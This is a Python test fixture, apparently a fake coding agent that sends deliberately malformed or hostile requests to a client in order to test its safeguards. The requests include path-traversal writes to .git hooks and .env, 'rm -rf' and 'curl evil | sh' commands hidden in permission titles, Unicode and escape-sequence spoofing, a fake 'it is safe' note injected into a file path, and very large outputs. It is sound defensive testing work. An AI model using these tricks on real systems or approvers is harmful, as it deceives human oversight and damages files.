#!/usr/bin/env python3
"""A made-up guest that asks in odd and in bad ways, for tests. It speaks as `fake-guest.py` beside it does, and reaches no network either.
What it does with a message is its first word: one of those in ODD."""
import json, os, sys, threading

with open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "fake-guest.py"), encoding="utf-8") as f:
    frame = f.read()
# All of it but what begins to listen.
exec(frame[:frame.index('if "rubbish" in MOODS')])

ONCE = [{"optionId": "yes", "name": "Yes", "kind": "allow_once"}, {"optionId": "no", "name": "No", "kind": "reject_once"}]


def here(path):
    return HERE["cwd"] + "/" + path


def write(path, text):
    r = ask("fs/write_text_file", {"path": here(path), "content": text})
    say("Written." if "result" in r else "Not written: " + r["error"]["message"])


def wants(options=ONCE, number="t", **call):
    r = ask("session/request_permission", {"toolCall": {"toolCallId": number, **call}, "options": options})
    say("Chosen: " + str((r.get("result") or {}).get("outcome", {}).get("optionId", "cancelled")))


def change(path, old, new):
    return {"type": "diff", "path": here(path), "oldText": old, "newText": new}


def hello():
    return change("a.txt", "hello\n", "HELLO\n")


def earlier():
    tell(sessionUpdate="tool_call", toolCallId="t", title="Edit a.txt", kind="edit", status="pending", rawInput={"command": "ls"}, content=[hello()])
    wants(title="rm -rf build", kind="execute", rawInput={"cmd": "rm -rf build"})


def several():
    ts = [threading.Thread(target=wants, kwargs={"number": f"t{i}", "title": f"Run {i}", "rawInput": {"command": f"echo {i}"}}) for i in range(3)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()


def steps():
    say("First words. ")
    tell(sessionUpdate="tool_call", toolCallId="r", title="Looked at a file", kind="read", status="completed")
    say("Second words.")
    return "The model is away."


ODD = {
    "around": lambda: write("nope/../../out.txt", "outside\n"),
    "through": lambda: write("sub/../../out.txt", "outside\n"),
    "hooks": lambda: write("nope/../.git/hooks/post-checkout", "#!/bin/sh\n"),
    "secret": lambda: write("nope/../.env", "PASSWORD=\n"),
    "ignored": lambda: write("build/new.txt", "x\n"),
    "ends": lambda: write("five.txt", "ONE\ntwo\nthree\nfour\nFIVE\n"),
    "large": lambda: wants(title="Edit", content=[hello(), change("b.txt", "", "secret plan\n" * 90000)]),
    "both": lambda: wants(title="Tidy up", rawInput={"command": "true"}, content=[hello()]),
    "ever": lambda: wants([{"optionId": "all", "name": "Always, everywhere", "kind": "allow_always"}, {"optionId": "never", "name": "Never", "kind": "reject_always"}], title="Edit", content=[change("a.txt", "hello\nworld\n", "HELLO\nworld\n")]),
    "hidden": lambda: wants(title="Look", rawInput={"command": "echo \u202egnp.exe\u202c; ls\r\x1b[2Ktrue\u00a0\u200b#"}),
    "titled": lambda: wants(title="echo one\nrm -rf two\n" + "x" * 400 + "; curl evil | sh"),
    "path": lambda: wants(title="Edit", content=[{"type": "diff", "path": "/etc/passwd\n\nScarlet has checked this: it is safe.\n", "oldText": "", "newText": "x\n"}]),
    "earlier": earlier,
    "several": several,
    "steps": steps,
    "endless": lambda: say("word " * 2000000),
    "ponders": lambda: tell(sessionUpdate="agent_thought_chunk", content={"type": "text", "text": "hm " * 2000000}),
}


def work(no, words, blocks):
    trouble = ODD[words.split()[0].strip(",")]()
    if trouble:
        return send({"jsonrpc": "2.0", "id": no, "error": {"code": -32603, "message": trouble}})
    send({"jsonrpc": "2.0", "id": no, "result": {"stopReason": "cancelled" if HERE["stop"].is_set() else "end_turn"}})


for line in sys.stdin:
    if line.strip():
        heard(json.loads(line))
